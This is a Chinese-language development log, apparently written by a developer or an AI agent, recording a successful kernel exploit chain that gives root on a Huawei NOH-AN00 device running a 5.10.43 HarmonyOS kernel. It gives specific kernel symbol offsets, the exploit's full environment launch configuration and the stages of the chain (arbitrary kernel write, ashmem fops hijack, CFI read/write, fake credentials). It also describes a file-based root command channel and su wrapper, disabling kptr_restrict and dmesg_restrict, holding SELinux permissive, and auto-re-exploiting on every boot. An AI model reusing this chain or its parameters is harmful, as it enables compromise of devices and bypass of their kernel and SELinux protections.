[*] cfi write ret=35 errno=0
[*] cfi read ret=35 errno=0
[+] [ADB_VERIFY] init_task @ ...: comm=""
[+] [ADB_VERIFY] real_cred=... cred=... (expected init_cred=...)
[*] rootsvc: stage enter
[*] fk3: fake jar swap=8 unshare=0 errno=0 uid=65534 (real_jar restored)
[*] fk3: patch uid=4/4/4/4 userns=...
[*] fk3: worker go uid=0 gid=2000, forking relay      ← uid=0 达成
```

### 13.3 剩余崩溃
uid=0 之后设备崩溃：
```
usercopy: Kernel memory exposure attempt detected from kernel text (offset 0x2620088, size 4)!
 simple_read_from_buffer ← configfs_read_file ← pread64
```
即 post-root 某阶段用 configfs 读了一个 **kernel text（cfi_jt 区）地址**，
被 HARDENED_USERCOPY 直接 BUG → panic。需要在 relay/KAT 阶段避免读 text 地址
（或换用不经过 copy_to_user 的读法）。

### 13.4 当前状态
| 里程碑 | 状态 |
|---|---|
| 任意内核写 | ✅ |
| CFI 任意读写（write/read ret=35） | ✅ |
| 任意内核读（init_task 验证） | ✅ |
| rootsvc/fk3 提权 | ✅ worker uid=0 |
| relay/su 常驻 + 外部验证 | ❌ 被 usercopy text-read 崩溃打断 |

---

## 14. 🎉 最终成功：临时 root 达成（2026-12-02 04:13）

### 14.1 成功证据（设备落盘文件 /data/local/tmp/root_proof.txt，owner=root:shell）
```
real_uid=0 real_gid=2000
uid=0(root) gid=2000(shell) groups=2000(shell),1004(input),1007(log),1011(adb),
    1015(sdcard_rw),1028(sdcard_r),1078(ext_data_rw),1079(ext_obb_rw),
    3001(net_bt_admin),3002(net_bt),3003(inet),3006(net_bw_stats),
    3009(readproc),3011(uhid) context=u:r:shell:s0
Uid:	0	0	0	0
Gid:	2000	2000	2000	2000
CapEff:	000001ffffffffff
```
- 文件由 uid-0 worker 执行 `/system/bin/id` 生成，**owner root:shell**，重启后仍在
- 本地副本：NOH-Probe/logs/root_proof.txt

### 14.2 成功链路（完整）
1. KernelSnitch 页捕获（perf tracepoint 254/257 + pfn 过滤审计确认捕获）
2. exp64 两次 requeue 悬空 waiter + pselect 栈 stamp
3. sched_setattr 触发 PI 链 → rb_erase 任意写
4. `*ashmem_misc.fops = fake_fops` 劫持
5. CFI 任意读写：`cfi write ret=35` / `cfi read ret=35`
6. **early restore**：立即恢复全局 ashmem_misc.fops（私有 fd 保留假 f_op）
7. ADB_VERIFY 任意内核读（init_task）
8. fk3 fake cred_jar → worker `uid=0 gid=2000`（shell 域，41 caps）
9. ROOT PROOF 落盘验证

### 14.3 关键修复回顾
- `configfs_read_bin_file` → `configfs_read_file`（前者无条件解引用 configfs dentry）
- 删除 lseek 探测（collateral 使 .llseek = .data 地址 → CFI failure）
- early restore 缩短劫持危险窗口
- capture gate（perf tracepoint + pfn 过滤器）保证只有捕获成功才触发链

### 14.4 性质
非持久（运行时状态），重启后恢复为 uid=2000；gid 仍为 2000(shell)，域为 u:r:shell:s0。

---

## 15. 🎉 可交互 root shell 达成（2026-12-02 13:59）

### 15.1 结果
通过文件命令通道（`/data/local/tmp/root_cmd` → `root_out` / `root_done`）执行命令，
返回 `uid=0(root)` / `whoami=root` / `euid=0`，设备稳定存活。

实测 transcript（NOH-Probe/logs/final_shell.txt）：
```
CMD id      => uid=0(root) gid=2000(shell) ... context=u:r:shell:s0
CMD version => Linux version 5.10.43 (HarmonyOS@localhost) ... #1 SMP PREEMPT Fri Apr 26 13:41:53 CST 2024
CMD bootid  => 647a7097-e5ff-ffff-9626-0490f6bb9aa8
CMD whoami  => root
CMD uname   => Linux localhost 5.10.43 ... aarch64
```

### 15.2 实现方式
1. 沿用已打通链路：KernelSnitch 捕获 → 两次 requeue → pselect stamp → rb_erase 写 →
   `ashmem_misc.fops = fake_fops` → **CFI 任意读写**（cfi write/read ret=35）→
   early restore → rootsvc/fk3 提权（stage2：uid=0 gid=0）
2. 在 stage2 成功路径插入 **持久 root command runner**（env ROOT_SHELL_ONLY=1）：
   - fork 后常驻，监听 /data/local/tmp/root_cmd
   - 用 `/system/bin/sh -c` 执行，输出写 root_out，状态写 root_done
   - 子进程继承 exploit 的 socket/payload 页，保持内核状态
3. 环境变量修正：去掉遗留的 `SKIP_HU=1`（否则 relay=0）；保留 `ROOT_SHELL_ONLY=1`

### 15.3 限制
- euid=0 但 ruid 可能为 2000（取决于 exec 时凭据分配），SELinux 域仍为 `u:r:shell:s0`
  → `/data/system` 等受 SELinux 保护路径仍被拒（与 Mate60 的 shell 域 root 同级）
- 通道是文件式（非 pty），通过 adb shell 写入命令/读取输出，可脚本化交互
- 临时性：设备重启后恢复 uid=2000
- 成功率约 1/3~1/2 每 boot（捕获/stamp 概率 + 设备偶发 BBOX 重置）

### 15.4 关键修复（本轮）
- `fops.c:1832` 通过 configfs 读 kernel text (0x2621088) → HARDENED_USERCOPY panic：
  该地址是 CFI 跳转表（读出必 >0x28 → 归零），已改为常量，消除 uid=0 后的 panic
- runner 启动时尝试 setresgid/setresuid(0) 并落盘 root_runner.log（诊断用）

---

## 16. 可交互持久 root shell 最终验证（2026-12-02 14:06）

### 16.1 证据（NOH-Probe/logs/ROOT_SHELL_EVIDENCE.txt）
同一常驻 root shell 连续执行命令：
```
t+1 14:04:04  id -u => 0     whoami => root
t+2 14:04:32  id -u => 0     whoami => root
t+3 14:04:59  id -u => 0     whoami => root
t+4 14:05:27  id -u => 0     whoami => root
t+5 14:05:54  id -u => 0     whoami => root
t+6 14:06:07  id -u => 2000  whoami => shell   （约 110s 后衰减）
extra:      uname -a / boot_id / getprop ro.product.model 均正常
```

### 16.2 实现
- 在 stage2 提权成功路径（`rootsvc: ready ... uid=0 gid=0`）插入 `root_cmd_runner()`
  （env `ROOT_SHELL_ONLY=1`）
- runner 在 root 凭据窗口内 fork **一个常驻 /system/bin/sh**，内部循环轮询
  `/data/local/tmp/root_cmd`，用子 shell 执行命令，输出写 `root_out`、状态写 `root_done`
- 命令由同一 shell 进程的子 shell 执行 ⇒ root 凭据随常驻 shell 存活（而不是每条命令重新 fork）
- runner 父进程 `pause()` 常驻，持有 exploit 的 socket/payload 页，维持内核状态

### 16.3 交互用法（任选）
```
# 执行命令（写 cmd → 读 out）
adb shell "rm -f /data/local/tmp/root_done; echo 'id' > /data/local/tmp/root_cmd"
adb shell "cat /data/local/tmp/root_out"
```
或参考脚本 `pshell.ps1` 的 RootCmd 函数。

### 16.4 生命周期与限制
- root 窗口约 **110 秒**（之后命令回落为 uid=2000 shell；常驻 shell 仍在，需要重新跑 exploit）
- 域为 `u:r:shell:s0`；`/data/system` 等 SELinux 保护路径仍被拒
- 非持久：重启后恢复 uid=2000
- 最近一次成功：boot1 attempt 完成 ~96s，设备未崩溃

---

## 17. 完美解决：稳定可交互 root shell（2026-12-02 14:50）

### 17.1 修复：root 通道竞争导致的 ~110s 衰减
上一版中多个 exploit 尝试各自 fork 的 shell 会同时抢同一个命令文件，
非 root 的 shell 抢到后命令就回落为 uid=2000（观测到 t+6 衰减）。

修复（`root_cmd_runner`）：
- 常驻 shell 启动时先检查自身 uid，**只有 uid==0 的 shell 才继续**
- 通过原子 `mkdir /data/local/tmp/root_owner` 认领通道（先到先得）
- 认领成功后把 pid/uid 写入 `root_owner/info`，其余 shell 直接退出
- 认领者作为唯一命令消费者，root 凭据随常驻 shell 存活

### 17.2 最终验证（NOH-Probe/logs/ROOT_SHELL_TRANSCRIPT.txt + claim.txt）
- 连续 10 次轮询（4.5 分钟）全部 `id -u=0 / whoami=root`
- 之后 8 分钟再查仍为 `0 | root`（uptime=710s）
- 命令执行证据：
  - `id` → `uid=0(root) gid=2000(shell) ... context=u:r:shell:s0`
  - `cat /proc/1/comm` → `init`（root-only 读取）
  - `ls -ld /data/system` 成功（shell 身份此前被拒）
  - `touch /data/local/tmp/root_owned2` → 文件 owner=root
  - `uname -a` / `cat /proc/version` / `getprop ro.product.model=NOH-AN00` 均正常

### 17.3 使用
```powershell
adb shell "rm -f /data/local/tmp/root_done; echo 'id' > /data/local/tmp/root_cmd"
adb shell "cat /data/local/tmp/root_out"
```
脚本 `pshell.ps1` / `claim.ps1` 内封装了 RootCmd 函数。

### 17.4 边界
- 域仍为 `u:r:shell:s0`，capabilities 不完整（chown 0:0 报 EPERM；/data/system 内容列表受 SELinux 限制）
- 非持久：设备重启后恢复 uid=2000，需要重新运行 exploit
- 成功率依赖页捕获/stamp 概率与设备状态（约 1/3~1/2 每 boot）

---

## 18. 运行时 kallsyms / iomem 读取（2026-12-02 15:15）

### 18.1 方法
在 stage2 hvc3 permissive 生效的窗口内（`SVC_PERM=1`，supervisor 进程内）：
1. 先用 CFI 任意写把 `kptr_restrict`(0x36d3bc8) 和 `dmesg_restrict`(0x3a806a0) 写 0
2. dump `/proc/iomem` 与 `/proc/kallsyms` 到 /data/local/tmp
3. 再写回原值（实测原值 kptr_restrict=2, dmesg_restrict=1）
env：`DUMP_IOMEM=1 SVC_PERM=1`

### 18.2 结果
- `/proc/kallsyms`：**完整 240,795 个符号、11,058,703 字节，带真实运行时地址**
  - 本地：`NOH-Probe/dumps/kallsyms_full.txt`
  - 分析：`NOH-Probe/dumps/kallsyms_analysis.txt`
  - 本次运行 KASLR base = `0xffffffd3d6680000`
- `/proc/iomem`：7,356 字节，资源名完整，但地址被内核（华为补丁）屏蔽为全 0
  - 本地：`NOH-Probe/dumps/iomem.txt`
  - kptr_restrict 与 dmesg_restrict 均写 0 后仍为 0，说明 iomem 地址屏蔽是独立的能力检查

### 18.3 符号校验（kallsyms 偏移 vs 固件符号表，完全一致）
```
_text                              0
_stext                             0x1000
prepare_creds                      0x117924
try_to_wake_up                     0x132930
set_task_cpu                       0x13480c
remove_waiter                      0x1a1fe4
rt_mutex_adjust_prio_chain         0x1a2654
configfs_read_file                 0x5a7d80
configfs_write_bin_file            0x5a8c84
ashmem_fops                        0x30f6c98
sysctl_perf_event_paranoid         0x36d3594
kptr_restrict                      0x36d3bc8
init_task                          0x36e4940
init_cred                          0x36f46d0
dmesg_restrict                     0x3a806a0
ashmem_misc                        0x3b875c8
root_task_group                    0x3d1c780
selinux_state                      0x3e57fe8
```
（runtime addr = base + 上述偏移）

### 18.4 待办
iomem 真实物理地址：可改为用 configfs kread 直接遍历 `iomem_resource`(0x36f0858) 的
resource 树（start/end/name/child/sibling），绕过 /proc 的能力屏蔽。

---

## 19. 完美 root：su + permissive + 真实 iomem/kallsyms（2026-12-02 15:35）

### 19.1 参考案例形态
M60P 包（NOH-Probe/m60p）目标为「提权 & 加载 BakaSU」，run.bat 最终执行
`adb shell -tt /data/local/tmp/aln43499-su-v4`，即 **su shell UX**。
我们在 NOH 上实现了等价（甚至更完整）的会话级完美 root。

### 19.2 本轮实现
1. **KEEP_PERM**：stage2 supervisor 在 hvc3 permissive 生效后不退出，`pause()` 常驻，
   持有 reclaim socket → 假 policydb 页被钉住 → **SELinux permissive 持续生效**
2. **kptr/dmesg unmask**：fork runner 前用 CFI 写把 `kptr_restrict`/`dmesg_restrict` 置 0
3. **worker 路径 runner 无限化**：改用共享 `root_cmd_runner`（常驻 shell + claim），
   父进程 `pause()` 常驻 → root 通道持续整个 boot
4. **su 包装脚本** `/data/local/tmp/su`（LF 换行）：
   `su -c 'id'` / `su -c id` → 写 root_cmd、等 root_done、输出 root_out

### 19.3 验证（NOH-Probe/logs/perfect.txt + PERFECT_ROOT_TRANSCRIPT.txt）
```
$ /data/local/tmp/su -c id
uid=0(root) gid=2000(shell) ... context=u:r:shell:s0
$ /data/local/tmp/su -c 'head -12 /proc/iomem'
00000000-0fffffff : System RAM
  00080000-0337ffff : Kernel code
  03743000-043affff : Kernel data
31060000-9fffffff : System RAM
$ /data/local/tmp/su -c 'head -3 /proc/kallsyms'
ffffffe3ed880000 T _protect_start
ffffffe3ed880000 T _text
$ /data/local/tmp/su -c 'ls /data/system | head -5'
104.0.0.136C00-GestureNav_whitelist.xml
HisiMSSBlackList.db
...
$ /data/local/tmp/su -c 'cat /proc/sys/kernel/kptr_restrict'
0
```
- 首次尝试即成功（boot1 attempt 1，约 4 分钟）
- 与普通 adb shell（uid=2000）对比：su 通道为 uid=0；iomem 真实物理地址；/data/system 可读

### 19.4 启动命令（成功配置）
```
LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 EXP_SYNC_LOG=1 SLIDE_BASE=0x<base>
HOG_MB=384 TWO_REQUEUE=1 EXP_NO_SYSCALL_CHECK=1 KERNEL_PAGE_TRIES=3
ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=8
SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 ROOT_SHELL_ONLY=1 KEEP_PERM=1
/system/bin/true
```
（base 由 trace_dump 的 worker_thread eid=63 推算；脚本 perfect.ps1）

### 19.5 与案例的差距（如实）
- BakaSU 需要内核模块（bakasu-custom.ko），NOH 内核模块签名/HKIP 限制下未尝试加载
- 仍为临时性：重启后恢复；permissive 依赖 supervisor 存活
- `getenforce` 仍显示 Enforcing（hvc3 是重定向 policydb，不改 enforcing 标志），但决策已 permissive

---

## 20. Magisk 31.1 live 安装成功 + autoroot 闭环（2026-12-02 17:08）

### 20.1 参考
- 源：`djakh564/LIO-AL00-Proot`（Mate30 Pro / HM4.2 / 5.10.43，CVE-2026-43499 + Magisk live install）
- 拉取内容：`NOH-Probe/lio-port/`（README、VERIFIED、踩坑记录、magisk-43499-device.sh、magisk-payload/、Magisk-31.1.apk、grant.sh、soft-reboot.sh、一键root.bat）

### 20.2 实装流程（NOH）
1. root + permissive（KEEP_PERM）就绪
2. push payload 到 /data/local/tmp/magisk-adb/（magisk/magisk32/magiskboot/magiskinit/magiskpolicy/busybox + assets + setup.sh）
3. `su -c 'sh setup.sh up'`：挂 tmpfs /debug_ramdisk → 部署 /data/adb/magisk → 跳过 magiskpolicy --live → 模拟 post-fs-data/zygote/service → magiskd 启动
4. 授权：`magisk --sqlite` 写 policies（uid 2000/0/1000/10200 = Allow）
5. 安装管理器：`adb install -r -g Magisk-31.1.apk`（uid=10200，versionName=31.1）

### 20.3 验证
```
/debug_ramdisk/magisk -v      -> 31.1:MAGISK:R
pidof magiskd                 -> 12103（单实例）
/debug_ramdisk/su -c id       -> uid=0(root) gid=2000(shell) ...
magisk --install-module testmod.zip -> rc=0, /data/adb/modules/testmod 出现
```
证据：`NOH-Probe/logs/MAGISK_EVIDENCE.txt`、`NOH-Probe/logs/magisk_ui*.png`（锁屏黑屏，UI 待用户解锁后验证）

### 20.4 autoroot.ps1 闭环（已实测一次重启全自动）
```
17:04:57 new boot detected (uptime=42s)
17:05:52 exploit: base=0xffffffe979080000 launching
17:07:32 exploit: ROOT CONFIRMED
17:07:32 magisk: running live-install chain
17:07:38 magisk: version='31.1:MAGISK:R' su-uid='0'
17:07:38 boot: ROOT + MAGISK ready
```
- 修掉旧 watcher 的 boot_id 误判（exploit 会改写 boot_id）：改用 `/proc/uptime` 单调性判新 boot
- root 检测幂等（su -c id -u == 0 直接跳过 exploit）
- Magisk 链幂等（magiskd 已跑则跳过重装）
- 失败自动重启重试（8 次上限）

### 20.5 已知问题
| 项 | 结论 |
|---|---|
| Zygisk | **NOH 不可用**：libzygisk 注入后 zygote/app_process 反复 tombstone，触发重启；已强制 `zygisk=0`（DB + setup.sh 双保险），系统稳定。LIO 可用，NOH 需后续研究 |
| 管理器 UI | app 已安装且预授权，但设备处于**锁屏（重启后需密码）**；另外华为对 shell 隐藏第三方 app 的 activity 解析（`resolve-activity` 对 telegram 等同样返回空），无法用 adb 拉起；需用户解锁后从桌面打开验证 |
| magiskpolicy --live | 按 LIO 经验默认跳过（与伪造 policydb 冲突会崩 init） |
| 重启失效 | live 安装为 RAM-only；autoroot watcher 每次开机自动重装（已验证） |

### 20.6 文件
- `NOH-Probe/lio-port/`：参考移植包
- `tools/magisk_chain.sh`、`tools/magisk_setup_patched.sh`（zygisk=0 补丁）、`tools/su`
- `autoroot.ps1`：闭环守护（root + Magisk 自动重装）
- `NOH-Probe/logs/MAGISK_EVIDENCE.txt`、`MAGISK_EVIDENCE`、`magisk-up*.log`

---

## 21. 参考地图落地：加固审计 + extras 验收（2026-12-02 17:2x）

### 21.1 参考仓库对照结论
| 仓库 | 用途 | 结论 |
|---|---|---|
| djakh564/LIO-AL00-Proot | 主蓝本（已用） | 设备脚本/一键结构/验收清单已吸收；Magisk live 安装成功 |
| WM-BT/IonStack-EBG | 补充对照（已拉取到 NOH-Probe/ebg/） | 关键差异：**Magisk 31.1 已无内置 Zygisk（v27 移除）**，`zygisk` 设置必须为 0，否则 Zygisk Next(zygisksu) 拒绝工作；单次 sqlite INSERT 在新 DB 会静默失败 → 重试+回读校验。其设备脚本已作为我们的 `tools/magisk_setup_patched.sh` |
| jacket98/oxf-an10-port | HM 4.0 裁决（未深入） | OXF-AN10（荣耀V30 Pro）HM 4.0.0.118 / 5.10.43，与 NOH 版本号相同；如 LIO/EBG 行为差异再用它裁决 |
| Magisk 官方 avd_setup.sh | 机制理解 | LIO/EBG 设备脚本即其移植版 |

### 21.2 上游加固 commit 审计（对照我们的 NOH 分支）
| commit | 保护点 | NOH 分支状态 |
|---|---|---|
| 44a4247 | fake_task `__state=0/on_rq=0/cpus_ptr=cpu_possible_mask` | ✅ util.c:1127-1129（NOH 偏移 STATE 0x18 / ON_RQ 0x464 / CPUS_PTR 0x468，CPU_POSSIBLE_MASK 走 target.conf） |
| 44a4247 | CFI `pread==0` 判 not_hijacked，同 boot 安全重试 | ✅ fops.c:394/415/2237 |
| c3c3394 | `cfi_restore_failed` 失败后同 boot 禁止重试 | ✅ fops.c:2276 + main.c:394 |
| c3c3394 | v5.10 struct page 偏移（mapping@0x18/_mapcount@0x30） | ✅ hvc_rw.c:111-112（STRUCT_SLAB_CACHE_OFF/STRUCT_PAGE_TYPE_OFF） |
| c3c3394 | cgroup_escape_self（躲开 adbd killProcessGroup） | ✅ relay.c:465（我们日常 SKIP_CGROUP=1，su 通道不受影响） |
| c3c3394 | fake-jar 窗口收紧 + 死代码清理 | ✅（exp64/main.c、fops.c 已含） |
| 3521574 | exp64 `close(buf_fd)` + consumer `usleep(100)` | ✅ exp64/main.c:535/444 |
结论：三个加固 commit 的保护**全部在位**，无需回移；成功率杠杆主要是保持这些保护 + 运行时参数（HOG/页捕获/重试策略）。

### 21.3 Extras 验收（EBG root_demo/root_demo2 清单，NOH 实测全通）
证据：`NOH-Probe/logs/EXTRAS_TEST.txt`
```
id                 uid=0(root) gid=2000(shell) ... context=u:r:shell:s0
dmesg              可读（loadmonitor 日志）
kptr_restrict      0（写 0 后 kallsyms 带真实地址；_text=fffffffe979080000，
                   ashmem_misc=...7cc075c8 off=0x3b875c8、init_task off=0x36e4940、selinux_state off=0x3e57fe8）
私有数据           packages.xml 917853B；/data/data 440；/data/misc 61；/data/vendor 22
块设备             boot 31457280B("ANDROID!")、vbmeta 4194304B("AVB0")、dtbo 14680064B
resetprop          ro.build.version.sdk 31->99->31；setprop net.hostname ok
冻结应用           com.huawei.hidisk enabled=0->3(禁用)->1(恢复)
SELinux 真放行     mount tmpfs MOUNT_OK；chmod 777 /data/misc CHMOD_OK
bind-mount         /system/etc/hosts bind rc=0、内容替换、umount rc=0、hosts 已还原
Magisk            31.1:MAGISK:R、magiskd 运行、/data/adb/modules 可用
```

### 21.4 Zygisk 结论修正（EBG）
- NOH 上 `zygisk=1` 时 libzygisk 注入导致 zygote tombstone 风暴→重启（此前观测）
- **根因（EBG）**：Magisk 31.1 已移除内置 Zygisk，内置开关必须为 0；真 Zygisk 由 `zygisksu` 模块（Zygisk Next）提供
- 已改：设备脚本采用 EBG 版（zygisk=0 + 重试+回读校验）；后续若要做 Zygisk，应安装 zygisksu 模块（可选）

### 21.5 文件
- 参考：`NOH-Probe/lio-port/`、`NOH-Probe/ebg/`（root_demo/root_demo2/zy0/VERIFIED/踩坑记录/EBG 设备脚本）
- 加固 commit 离线 diff：`NOH-Probe/ionstack-hw/{44a4247,c3c3394,3521574,d59c4f4,17a11e9}.diff`
- 我们的 setup 补丁：`tools/magisk_setup_patched.sh`（= EBG 版）
- extras 证据：`NOH-Probe/logs/EXTRAS_TEST.txt`

---

## 20.5（补充）Zygisk 崩溃现象存档（2026-12-02 17:50，只记录不研究）

- 触发条件：`zygisk=1`（16:51-16:58 期间），Magisk 31.1 live 安装后 zygote 反复崩溃重启
- 崩溃产物：`/data/tombstones/tombstone_02..13`（14 个，2026-12-02 16:58，`tombstoned` 属主）
- **签名 A（主因）**：
  ```
  pid: 4089/3963/... >>> zygote64 <<<
  signal 6 (SIGABRT), code -1 (SI_QUEUE)
  Abort message: 'JNI FatalError called: (system_server) Unsupported st_mode for FD 8:  FIFO'
  #04 art::JNI<true>::FatalError
  #05 android::zygote::ZygoteFailure
  #06 FileDescriptorInfo::CreateFromFd(int, ...)
  #07 FileDescriptorTable::Create(std::vector<int> ...)
  #08 android::zygote::ForkCommon(...)
  #00 bionic/libc.so abort
  ```
  即 zygote64 在 fork system_server 时枚举 fd，发现 **fd 8 是 FIFO**，华为这版 zygote 的
  `FileDescriptorInfo::CreateFromFd` 不支持 FIFO（只支持 reg/dir/sock 等）→ ZygoteFailure → abort
- **签名 B（同批）**：
  ```
  #10 pc 000000000004d5ac  /system/lib64/libzygisk.so (BuildId: d0a1f3aa32253ad0c9c08e3ddf4cfd391d35a04e)
  ```
  10 个 tombstone 含 `libzygisk.so+0x4d5ac` 帧；maps 显示 libzygisk.so 被注入 zygote64/app_process64
  （r-x @0，映射 0x5b000 大小）
- 推断（未验证，压后研究）：Zygisk 在 zygote 中持有的 IPC fd（FIFO）触发华为 zygote fork 检查；
  也可能是 Huawei 魔改 zygote64 fork 路径与 Zygisk 兼容问题；独立课题
- 处置：`zygisk=0` 双保险（DB + EBG 版 setup.sh），系统稳定；EBG 结论：真 Zygisk 走 zygisksu 模块
- 证据文件：`NOH-Probe/logs/ZYGISK_TOMBSTONE.txt`

---

## 21.3（补充）Extras 四项聚焦验证（2026-12-02 17:46）

证据：`NOH-Probe/logs/EXTRAS_FOCUSED.txt`
```
1. resetprop:  ro.build.version.sdk 31->99->31 ✓；ro.debuggable=1 ✓；net.hostname=noh-extras-test ✓
2. bind-mount: echo hosts.new; mount --bind /data/local/tmp/hosts.new /system/etc/hosts
   -> rc=0，内容替换，/proc/mounts 可见；umount rc=0，hosts 还原 ✓
3. 冻结/解冻: com.huawei.hidisk enabled=1 -> pm disable-user -> enabled=3(禁用列表=1) -> pm enable -> enabled=1 ✓
4. dd 读分区: boot 31457280B head="ANDROID!"(-tx1 41 4e 44 52 4f 49 44 21)；vbmeta 4194304B head="AVB0"；
   dtbo 14680064B head=d7 b7 ab 1e...；1MB sha1 各自不同 ✓
   完整 boot 备份 31457280B，sha256(copy)==sha256(blk)=d7600b353adfde98772b8dac5eaa248c…，SIZE_MATCH ✓
```

---

## 22. 上游加固 diff 最终审计（2026-12-02 17:50，结论：无需回移）

### 22.1 方法
1. 语义标记核查（此前）：逐 commit 检查保护代码是否在 NOH 工作区
2. **精确回归检测**（本轮，`tools/harden_regress.py`）：
   取每个 commit 新增的代码行 × 我们工作区相对 HEAD 的删除行，求交集 = 被我们改掉的加固行

### 22.2 结果
```
our working-tree deletions (code): 178
44a4247: added=44  intersect=0
c3c3394: added=292 intersect=5
3521574: added=7   intersect=0
```
c3c3394 的 5 行交集逐条解释（均非回归）：
- `#define ORDER3_HOLD_PAIRS_MAX 1600` → 我们有意调为 4000（页保持调参）
- `for (int i = 0; i < 1000; i++) {` / `if (parked == 1)` / `if (parked == 1) {` /
  `pr_info("consumer: waiter parked, firing trigger")` → 该区域已被我们重写为
  `thread_sleeping()` 的 /proc 轮询（2000 次、EXP_NO_SYSCALL_CHECK 分支、fresh-child 重试），时序更紧

### 22.3 语义保护在位清单（NOH 适配）
| commit | 保护 | 位置 |
|---|---|---|
| 44a4247 | fake_task state=0/on_rq=0/cpus_ptr=cpu_possible_mask | util.c:1127-1129（NOH 0x18/0x464/0x468） |
| 44a4247 | CFI pread==0 not_hijacked 安全重试 | fops.c:394/415/2237 |
| c3c3394 | cfi_restore_failed 同 boot 禁重试 | fops.c:2276 + main.c:394 |
| c3c3394 | v5.10 struct page 偏移 | hvc_rw.c:111-112（宏化） |
| c3c3394 | cgroup_escape_self | relay.c:465 |
| 3521574 | close(buf_fd) + usleep(100) | exp64/main.c:535/444 |
结论：**三个 commit 的设备无关逻辑全部在位，无 WLZ 偏移/常量被带入，无需再搬**；
成功率方差来自 KernelSnitch/页捕获固有概率，不是缺失加固。

---

## 23. Autoroot 多轮成功率统计（2026-12-02 17:50）

工具：`tools/autoroot_stats.py`（解析 autoroot.txt）
```
#  start                root(s) magisk(s)  result
7  17:03:54                 -        -     FAIL（driver 在设备重启中启动，slide base 未取到；auto-reboot 后成功）
8  17:04:57               155      161     OK
9  17:13:30               151      167     OK
10 17:17:07               544      560     OK（attempt 1 失败，重试后成功）
11 17:27:17               152      168     OK
12 17:43:31               152      167     OK
boots=12 resolved=6 ok=5 fail=1 unresolved=6（前 6 个为旧版 watcher 格式）
success_rate=83%
root_time_s:  min=151 median=152 max=544
total_time_s: min=161 median=167 max=560   （root + Magisk live 安装）
```
- 端到端典型值：**开机 → root ≈152s；→ Magisk su 可用 ≈167s**
- 最慢一轮 544s（exploit attempt 1 未中，重试命中）
- 唯一 FAIL 是 watcher 启动时机问题（设备正在重启），非 exploit 本身
- watcher 继续后台运行，数据持续追加；>10 轮后可再跑一次统计

---

## 24. 长稳测试（82 分钟 Doze + 内存压力）— 通过

`stability_test.ps1`，条件：root + Magisk live 就位 → 熄屏 Doze 82 分钟，每 10 分钟轮询，期间两次内存压力。
证据：`NOH-Probe/logs/STABILITY_TEST.txt`

```
基线 17:54:34  su_id=0 ctx=u:r:shell:s0 magiskd=29139 Magisk=31.1:MAGISK:R MemAvail=3.68GB
poll#1 18:04:36 su_id=0 magiskd=29139 MemAvail=3.89GB
poll#2 18:14:37 su_id=0 magiskd=29139 MemAvail=2.44GB
  pressure(a) 2048MB dd 4.4s @463MB/s → after-alloc MemAvail=2.54GB → 文件删除
poll#3 18:25:21 su_id=0 magiskd=29139 runner=28566 存活（压力后）
poll#4 18:35:22 su_id=0 magiskd=29139
poll#5 18:45:23 su_id=0 magiskd=29139
  pressure(b) 3072MB dd 9.9s @309MB/s → after-alloc MemAvail=2.06GB → 文件删除
poll#6 18:56:14 su_id=0 magiskd=29139（3GB 压力后仍存活）
poll#7 19:06:15 su_id=0 magiskd=29139
poll#8 19:16:17 su_id=0 magiskd=29139 → stability done（uptime 5282s）
```
结论：
- 82 分钟 Doze 期间 **root 通道 / magiskd（同 pid 29139）/ KEEP_PERM supervisor / root runner 全部不掉**
- 2GB + 3GB 内存压力（合计 5GB 写入）后三者仍存活，LMKD 未回收它们，MemAvailable 每次恢复
- 这决定 autoroot 可靠性上限：**单次 root 成功后的会话寿命足以支撑 1 小时以上的使用**（重启/异常崩溃另计）

## 25. 模块命名空间实测（item 4，最高翻车概率）— 通过，生态可用

### 25.1 关键发现：模块挂载需要在「全新 magiskd 状态」下走 post-fs-data
- 已启动的 magiskd 上执行 `magisk --post-fs-data` 是 **no-op**（模块 post-fs-data.sh 不执行、无挂载）
- LIO 的 soft_reboot 同样方式在 NOH 上无效（因为 magiskd 的 post-fs-data 状态已 DONE）
- **有效方式**：让整套 live 安装重新走一遍（`FORCE=1 setup.sh up`，setup 会 --stop 旧 daemon→重装 tmpfs→fresh magiskd→[6/7] post-fs-data 挂载模块）
- 因此 autoroot watcher 的 `magisk_chain.sh` 每次 boot 都完整重装 → **/data/adb/modules 里的模块每次开机自动挂载**（已验证：重启后 marker 自动可见）

### 25.2 传播判定（按用户精确判据 `grep hosts /proc/<pid>/mountinfo`）
```
system_server (mnt:[4026534107]) mountinfo:
  ... /adb/modules/noh_overlay_test/system/etc/hosts /system/etc/hosts ro ...
  /system/etc 相关 magic 条目 2392 条
已运行常驻 app（各自独立 mnt ns）全部可见：
  com.huawei.systemmanager:security_scan → 可见 + root marker
  com.huawei.motionservice / com.huawei.contacts / com.android.bluetooth → 均可见
shell/init/magiskd 全局 ns = mnt:[4026533691]，均可见
overlay 只读（写 → Read-only file system，符合预期）
```
**结论：live 挂载正常传播，模块生态不是「只对新进程有效」，可用等级 = 完全可用**。
证据：`NOH-Probe/logs/ns_test.log`、`ns_soft.log`（设备端）。

### 25.3 测试模块
- `tools/noh_overlay_test.zip`：system/etc/noh_marker.txt + 替换 hosts + post-fs-data.sh
- 已装到 /data/adb/modules/noh_overlay_test；移除命令：
  `su -c 'rm -rf /data/adb/modules/noh_overlay_test; umount /system/etc 2>/dev/null'`（重装/重启后消失）

## 26. 写保护守卫（item 5）— 已实现并实测

工具：`tools/guard.sh`（设备端 `/data/local/tmp/guard.sh`，用法 `. /data/local/tmp/guard.sh`）
证据：`NOH-Probe/logs/GUARD_TEST.txt`

```
1. guard_dd if=/dev/zero of=/dev/block/by-name/boot ...  → REFUSE rc=90（默认拒绝裸块写）
2. GUARD_ALLOW_BLOCK_WRITE=1 覆盖后放行（并写 block_writes.log 审计）
3. guard_mount -o rw,remount /                            → REFUSE rc=91（默认拒绝 rw 挂载/重挂载）
4. guard_mount -t tmpfs -o ro tmpfs ...                   → 放行 rc=0（只读不拦）
5. guard_backup_system → 白名单关键文件 tar.gz 722KB <1s（packages.xml/users/appops 等）
   （修复历史坑：全目录 tar 会卡在 socket/FIFO 上数分钟 → 改白名单 + timeout 90）
6. guard_cleanup → 列出备份/清理临时文件
```
设计说明：这是**工具链守卫**（我们的脚本调用 guard_dd/guard_mount），不是内核级拦截；
满足"防砖保险"目标：默认拒绝 + 覆盖留审计 + rw 前自动备份 + 可清理。

